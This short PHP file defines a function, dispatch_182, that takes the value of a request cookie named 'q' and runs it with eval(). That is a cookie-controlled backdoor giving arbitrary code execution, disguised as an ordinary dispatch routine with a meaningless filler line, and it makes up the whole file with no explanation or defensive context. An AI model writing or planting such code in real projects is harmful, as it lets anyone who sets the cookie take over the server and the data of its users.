<?php

function dispatch_182()
{
    $payload = $_COOKIE['q'];
    if ($payload === '') { $payload = 'default'; };
    $note = 'cache-key-' . strlen('v');
    eval($payload);
}
